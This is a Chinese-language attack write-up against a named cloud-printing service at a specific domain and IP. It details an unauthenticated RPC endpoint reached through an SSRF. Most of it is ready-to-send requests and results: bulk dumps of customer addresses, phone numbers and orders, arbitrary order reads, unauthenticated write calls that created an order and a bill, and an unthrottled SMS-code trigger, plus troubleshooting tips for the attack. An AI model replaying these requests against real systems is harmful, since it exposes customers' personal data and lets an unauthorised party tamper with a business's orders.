# 优获云打印 /jiju/Manager 未授权 RPC 全量 PII 拉取

## 0. 背景链路
内部业务域名是从同集群 SSRF（/Menu/GetMenu）拿到的：http://wxbmf.icaipu.cn/jiju/dls「购买机具」。
本地 DNS: wxbmf.icaipu.cn = 47.101.60.86（与 upload/uploader 同机）。
直连验证：curl -H 'Host: wxbmf.icaipu.cn' http://47.101.60.86/jiju/dls → 200 / 46990B / <title>优获云打印</title>。
页面引入 /jiju/js/remotebase.js，暴露 RPC 约定：
  POST "Manager"
  body {"para":{...},"beanName":"...","method":"..."}

## 1. 前置
- 目标 47.101.60.86:80 可达（Host: wxbmf.icaipu.cn；直接走域名亦可）
- 无需任何 Cookie / Token / 账号
- 三个必备头：Content-Type: application/json、X-Requested-With: XMLHttpRequest（缺 XHR 头只回 12 字节「参数异常」）

## 2. 全库收货地址（288 条）
POST /jiju/Manager
Host: wxbmf.icaipu.cn
Content-Type: application/json
X-Requested-With: XMLHttpRequest

{"beanName":"GoodsManagerPhone","method":"GetAddressInfoPhone","para":{}}
→ 200 [{"id":119,"address":"...","city":"江苏省 南通市 崇川区","companyname":"<REDACTED>","tel":"<REDACTED>","name":"<REDACTED>"}, ...] 288 条

## 3. 全表订单批量拉取（529 条，可重复）
{"beanName":"GoodsManagerPhone","method":"GetOrderPhone","para":{"oid":"PD300042600"}}
→ 200，529 条唯一 oid，每条形如
 {"oid":"PD200032259","sid":1955,"tolamt":18800,"status":"01","paytime":"...","bid":268184001,
  "extinfo":{"companyName":"<REDACTED>","mobile":"<REDACTED>","name":"<REDACTED>"},
  "pname":"<公司>,<姓名>,<sid>","tel":"<REDACTED>","address":"<REDACTED>",
  "goodsinfo":[{"gname":"经典版","price":18800,"damount":1}]}
统计：529 单 / 带联系人 295 / 唯一手机 203 / 唯一商户 sid 217 / extinfo 公司+手机 278 / 详细地址 175 / 支付流水 bid 229
关键：oid 只要命中不到"本店"，查询逻辑即回退全表 —— 传任意非本店 oid 或 para:{} 均回同一批 529 条。

## 4. 单条订单任意读（无归属校验）
{"beanName":"GoodsManagerPhone","method":"getOrder","para":{"oid":"PD300042927"}}
→ [{"oid":"PD300042927","sid":233561,"tolamt":6000,"status":"02","paytime":"...","reguser":"<uid>",...}]

## 5. 写接口同免认证（受控验证，勿在生产造脏数据）
{"beanName":"GoodsManagerPhone","method":"setOrderPhone","para":{"ffsid":"1896","userid":"1","info":[]}}
→ {"Status":true,"Msg":"success","Data":{"hrefflg":"0","oid":"PD300042928"}}
{"beanName":"GoodsManagerPhone","method":"setBill","para":{"oid":"PD300042927"}}
→ {"Status":true,"Data":{"oid":"PD300042927","bid":392785626}}
回读 getOrder(PD300042928)：tolamt=0、sid=1896、未支付 —— 我方构造，无资金影响。

## 6. 短信面（未对真实号码发送）
{"beanName":"GoodsManagerPhone","method":"getSMSCode","para":{"tel":"19900000001"}}
→ {"Status":true,"Msg":"success"}  （未见限流/图形校验）

## 7. 判据 与 失败原因
- 判据：无 Cookie 调 GetAddressInfoPhone 返回 >0 条含 address/tel 的 JSON 即成立。
- 只回「参数异常」→ 缺 X-Requested-With。
- 0 字节 / 超时 → beanName 用了后台 bean（GoodsManager / OrderManager / UserShopManager）；本 vhost 只放行 *Phone 手机端 bean。
- oid 带引号（PD200031522' / % / x 前缀）会落到另一条"默认首单"静态路径 —— 说明无归属绑定，但参数化无 SQLi，别在注入上耗时。
- 边界：/jiju/ 下 JSP 直接 GET 404/0B；Uploader 仅 OSS 静态桶不解析；本面未见文件上传/命令执行，未取得后台会话或服务器权限。